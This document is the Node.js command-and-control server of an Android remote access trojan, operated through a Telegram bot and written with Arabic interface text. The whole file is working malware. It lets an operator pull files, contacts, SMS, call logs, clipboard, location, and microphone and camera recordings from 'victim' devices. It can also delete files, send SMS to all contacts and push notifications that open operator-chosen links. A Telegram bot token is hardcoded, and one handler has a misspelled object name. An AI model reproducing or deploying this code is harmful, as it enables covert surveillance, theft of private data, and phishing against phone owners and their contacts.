const express = require('express');
const webSocket = require('ws');
const http = require('http')
const telegramBot = require('node-telegram-bot-api')
const uuid4 = require('uuid')
const multer = require('multer');
const bodyParser = require('body-parser')
const axios = require("axios");

const token = '8896696179:AAEhkMKC804uaQQ3tUtYOtI5COyFWlzLSgY'
const id = '8636156155'
const address = 'https://www.google.com'

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({server: appServer});
const appBot = new telegramBot(token, {polling: true});
const appClients = new Map()

const upload = multer();
app.use(bodyParser.json());

let currentUuid = ''
let currentNumber = ''
let currentTitle = ''

app.get('/', function (req, res) {
    res.send('<h1 align="center">تم رفع الخادم بنجاح 🚀</h1>')
})

app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname
    appBot.sendDocument(id, req.file.buffer, {
            caption: `📥 رسالة من الجهاز <b>${req.headers.model}</b>`,
            parse_mode: "HTML"
        },
        {
            filename: name,
            contentType: 'application/txt',
        })
    res.send('')
})
app.post("/uploadText", (req, res) => {
    appBot.sendMessage(id, `💬 رسالة نصية من الجهاز <b>${req.headers.model}</b>\n\n` + req.body['text'], {parse_mode: "HTML"})
    res.send('')
})
app.post("/uploadLocation", (req, res) => {
    appBot.sendLocation(id, req.body['lat'], req.body['lon'])
    appBot.sendMessage(id, `📍 موقع جغرافي من الجهاز <b>${req.headers.model}</b>`, {parse_mode: "HTML"})
    res.send('')
})
appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4()
    const model = req.headers.model
    const battery = req.headers.battery
    const version = req.headers.version
    const brightness = req.headers.brightness
    const provider = req.headers.provider

    ws.uuid = uuid
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider
    })
    AppBot.sendMessage(id,
        `🟢 <b>تم اتصال جهاز جديد بنجاح</b>\n\n` +
        `📱 موديل الجهاز : <b>${model}</b>\n` +
        `🔋 البطارية : <b>${battery}</b>\n` +
        `🤖 إصدار الأندرويد : <b>${version}</b>\n` +
        `💡 سطوع الشاشة : <b>${brightness}</b>\n` +
        `📶 المزود : <b>${provider}</b>\n` +
        `⌨️ افتح الكيبورد أو اضغط /start`,
        {parse_mode: "HTML"}
    )
    ws.on('close', function () {
        appBot.sendMessage(id,
            `🔴 <b>تم انقطاع اتصال الجهاز</b>\n\n` +
            `📱 موديل الجهاز : <b>${model}</b>\n` +
            `🔋 البطارية : <b>${battery}</b>\n` +
            `🤖 إصدار الأندرويد : <b>${version}</b>\n` +
            `💡 سطوع الشاشة : <b>${brightness}</b>\n` +
            `📶 المزود : <b>${provider}</b>\n` +
            `⌨️ افتح الكيبورد أو اضغط /start`,
            {parse_mode: "HTML"}
        )
        appClients.delete(ws.uuid)
    })
})
appBot.on('message', (message) => {
    const chatId = message.chat.id;
    if (message.reply_to_message) {
        if (message.reply_to_message.text.includes('📞 يرجى الرد برقم الهاتف المراد إرسال الرسالة إليه')) {
            currentNumber = message.text
            appBot.sendMessage(id,
                '✍️ <b>عظيم، الآن أدخل الرسالة التي تريد إرسالها إلى هذا الرقم</b>\n\n' +
                '• تذكر أن الرسالة لن تُرسل إذا تجاوز عدد الأحرف الحد المسموح به',
                {reply_markup: {force_reply: true}, parse_mode: "HTML"}
            )
        }
        if (message.reply_to_message.text.includes('✍️ عظيم، الآن أدخل الرسالة التي تريد إرسالها إلى هذا الرقم')) {
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message:${currentNumber}/${message.text}`)
                }
            });
            currentNumber = ''
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('👥 أدخل الرسالة التي تريد إرسالها إلى جميع جهات الاتصال')) {
            const message_to_all = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message_to_all:${message_to_all}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('📥 أدخل مسار الملف الذي تريد تحميله')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('🗑️ أدخل مسار الملف الذي تريد حذفه')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`delete_file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('📂 أدخل مسار المجلد المراد تصفحه واستعراض محتوياته')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`explore_dir:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('🎙️ أدخل المدة الزمنية لتسجيل الميكروفون')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`microphone:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('📷 أدخل المدة الزمنية لتسجيل الكاميرا الأساسية')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_main:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('🤳 أدخل المدة الزمنية لتسجيل الكاميرا الأمامية')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_selfie:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('💬 أدخل الرسالة المنبثقة')) {
            const toastMessage = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`toast:${toastMessage}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('🔔 أدخل النص الذي تريد ظهوره كإشعار')) {
            const notificationMessage = message.text
            currentTitle = notificationMessage
            appBot.sendMessage(id,
                '🔗 <b>عظيم، الآن أدخل الرابط الذي تريد فتحه بواسطة الإشعار</b>\n\n' +
                '• عندما ينقر الضحية على الإشعار، سيتم فتح الرابط الذي أدخلته',
                {reply_markup: {force_reply: true}, parse_mode: "HTML"}
            )
        }
        if (message.reply_to_message.text.includes('🔗 عظيم، الآن أدخل الرابط الذي تريد فتحه بواسطة الإشعار')) {
            const link = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`show_notification:${currentTitle}/${link}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('🎵 أدخل رابط الملف الصوتي الذي تريد تشغيله')) {
            const audioLink = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`play_audio:${audioLink}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
                '• ستتلقى الرد في اللحظات القادمة',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
    }
    if (id == chatId) {
        if (message.text == '/start') {
            appBot.sendMessage(id,
                '👑 <b>أهلاً بك في لوحة التحكم المركزية</b>\n\n' +
                '• إذا تم تثبيت التطبيق على الجهاز المستهدف، انتظر حتى يتم الاتصال\n\n' +
                '• عندما تتلقى رسالة الاتصال، فهذا يعني أن الجهاز متصل وجاهز لتلقي الأوامر\n\n' +
                '• انقر على زر تنفيذ أمر ثم اختر الجهاز المطلوب ثم حدد الأمر المراد تنفيذه\n\n' +
                '• إذا واجهتك أي مشكلة داخل البوت، أرسل الأمر /start\n\n' +
                'https://t.me/learn_h_ack',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.text == '📱 الأجهزة المتصلة') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '⚠️ <b>لا توجد أجهزة متصلة متاحة</b>\n\n' +
                    '• تأكد من تثبيت التطبيق على الجهاز المستهدف',
                    {parse_mode: "HTML"}
                )
            } else {
                let text = '📋 <b>قائمة الأجهزة المتصلة :</b>\n\n'
                appClients.forEach(function (value, key, map) {
                    text += `📱 موديل الجهاز : <b>${value.model}</b>\n` +
                        `🔋 البطارية : <b>${value.battery}</b>\n` +
                        `🤖 إصدار الأندرويد : <b>${value.version}</b>\n` +
                        `💡 سطوع الشاشة : <b>${value.brightness}</b>\n` +
                        `📶 المزود : <b>${value.provider}</b>\n\n`
                })
                appBot.sendMessage(id, text, {parse_mode: "HTML"})
            }
        }
        if (message.text == '⚡ تنفيذ أمر') {
            if (appClients.size == 0) {
                appBot.sendMessage(id,
                    '⚠️ <b>لا توجد أجهزة متصلة متاحة</b>\n\n' +
                    '• تأكد من تثبيت التطبيق على الجهاز المستهدف',
                    {parse_mode: "HTML"}
                )
            } else {
                const deviceListKeyboard = []
                appClients.forEach(function (value, key, map) {
                    deviceListKeyboard.push([{
                        text: `📱 ${value.model}`,
                        callback_data: 'device:' + key
                    }])
                })
                appBot.sendMessage(id, '🎯 <b>اختر الجهاز لتنفيذ الأمر عليه</b>', {
                    "reply_markup": {
                        "inline_keyboard": deviceListKeyboard,
                    },
                    parse_mode: "HTML"
                })
            }
        }
    } else {
        appBot.sendMessage(id, '⛔ <b>تم رفض الصلاحية</b>', {parse_mode: "HTML"})
    }
})
appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data
    const commend = data.split(':')[0]
    const uuid = data.split(':')[1]
    console.log(uuid)
    if (commend == 'device') {
        appBot.editMessageText(`🎛️ <b>اختر الأمر للجهاز :</b> <b>${appClients.get(data.split(':')[1]).model}</b>`, {
            width: 10000,
            chat_id: id,
            message_id: msg.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {text: '📱 التطبيقات', callback_data: `apps:${uuid}`},
                        {text: 'ℹ️ معلومات الجهاز', callback_data: `device_info:${uuid}`}
                    ],
                    [
                        {text: '📂 فتح الملفات', callback_data: `explore_dir:${uuid}`},
                        {text: '📥 جلب ملف', callback_data: `file:${uuid}`}
                    ],
                    [
                        {text: '🗑️ حذف ملف', callback_data: `delete_file:${uuid}`},
                        {text: '📋 الحافظة', callback_data: `clipboard:${uuid}`}
                    ],
                    [
                        {text: '🎙️ الميكروفون', callback_data: `microphone:${uuid}`},
                        {text: '📷 الكاميرا الأساسية', callback_data: `camera_main:${uuid}`}
                    ],
                    [
                        {text: '🤳 الكاميرا الأمامية', callback_data: `camera_selfie:${uuid}`},
                        {text: '📍 الموقع', callback_data: `location:${uuid}`}
                    ],
                    [
                        {text: '💬 رسالة منبثقة', callback_data: `toast:${uuid}`},
                        {text: '📞 المكالمات', callback_data: `calls:${uuid}`}
                    ],
                    [
                        {text: '📇 جهات الاتصال', callback_data: `contacts:${uuid}`},
                        {text: '📳 اهتزاز', callback_data: `vibrate:${uuid}`}
                    ],
                    [
                        {text: '🔔 إظهار إشعار', callback_data: `show_notification:${uuid}`},
                        {text: '✉️ الرسائل', callback_data: `messages:${uuid}`}
                    ],
                    [
                        {text: '📤 إرسال رسالة', callback_data: `send_message:${uuid}`},
                        {text: '🎵 تشغيل صوت', callback_data: `play_audio:${uuid}`}
                    ],
                    [
                        {text: '⏹️ إيقاف الصوت', callback_data: `stop_audio:${uuid}`},
                        {text: '👥 رسالة لجميع الجهات', callback_data: `send_message_to_all:${uuid}`}
                    ],
                ]
            },
            parse_mode: "HTML"
        })
    }
    if (commend == 'calls') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('calls');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'contacts') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('contacts');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'messages') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('messages');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'apps') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('apps');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'device_info') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('device_info');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'clipboard') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('clipboard');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'camera_main') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('camera_main');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'camera_selfie') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('camera_selfie');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'location') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('location');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'vibrate') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('vibrate');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'stop_audio') {
        appSocket.clients.forEach(function each(ws) {
            if (ws.uuid == uuid) {
                ws.send('stop_audio');
            }
        });
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '⏳ <b>طلبك قيد المعالجة</b>\n\n' +
            '• ستتلقى الرد في اللحظات القادمة',
            {
                parse_mode: "HTML",
                "reply_markup": {
                    "keyboard": [["📱 الأجهزة المتصلة"], ["⚡ تنفيذ أمر"]],
                    'resize_keyboard': true
                }
            }
        )
    }
    if (commend == 'send_message') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id, '📞 <b>يرجى الرد برقم الهاتف المراد إرسال الرسالة إليه</b>\n\n' +
            '• إذا كنت تريد إرسال رسائل قصيرة إلى أرقام محلية، يمكنك إدخال الرقم متبوعاً بصفر في البداية، وإلا فأدخل الرقم مع رمز الدولة',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"})
        currentUuid = uuid
    }
    if (commend == 'send_message_to_all') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '👥 <b>أدخل الرسالة التي تريد إرسالها إلى جميع جهات الاتصال</b>\n\n' +
            '• تذكر أن الرسالة لن تُرسل إذا كان عدد الأحرف في رسالتك أكثر من المسموح به',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'file') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '📥 <b>أدخل مسار الملف الذي تريد تحميله</b>\n\n' +
            '• لست بحاجة إلى إدخال مسار الملف بالكامل، فقط أدخل المسار الأساسي. على سبيل المثال، أدخل <b>DCIM/Camera</b> لتلقي ملفات المعرض.',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'delete_file') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '🗑️ <b>أدخل مسار الملف الذي تريد حذفه</b>\n\n' +
            '• لست بحاجة إلى إدخال مسار الملف بالكامل، فقط أدخل المسار الأساسي. على سبيل المثال، أدخل <b>DCIM/Camera</b> لحذف ملفات المعرض.',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'explore_dir') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '📂 <b>أدخل مسار المجلد المراد تصفحه واستعراض محتوياته</b>\n\n' +
            '• مثال: أدخل <b>Download</b> أو <b>DCIM</b> لعرض الملفات والمجلدات بداخله.',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'microphone') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '🎙️ <b>أدخل المدة الزمنية لتسجيل الميكروفون</b>\n\n' +
            '• ملاحظة: يجب إدخال الوقت بالأرقام بوحدة الثواني',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'toast') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '💬 <b>أدخل الرسالة التي تريد ظهورها على الجهاز المستهدف</b>\n\n' +
            '• الرسالة المنبثقة هي رسالة قصيرة تظهر على شاشة الجهاز لبضع ثوانٍ',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'show_notification') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '🔔 <b>أدخل النص الذي تريد ظهوره كإشعار</b>\n\n' +
            '• ستظهر رسالتك في شريط إشعارات الجهاز المستهدف مثل الإشعارات العادية',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
    if (commend == 'play_audio') {
        appBot.deleteMessage(id, msg.message_id)
        appBot.sendMessage(id,
            '🎵 <b>أدخل رابط الملف الصوتي الذي تريد تشغيله</b>\n\n' +
            '• ملاحظة: يجب إدخال الرابط المباشر للصوت المطلوب، وإلا فلن يتم تشغيل الصوت',
            {reply_markup: {force_reply: true}, parse_mode: "HTML"}
        )
        currentUuid = uuid
    }
});
setInterval(function () {
    appSocket.clients.forEach(function each(ws) {
        ws.send('ping')
    });
    try {
        axios.get(address).then(r => "")
    } catch (e) {
    }
}, 5000)
appServer.listen(process.env.PORT || 8999);
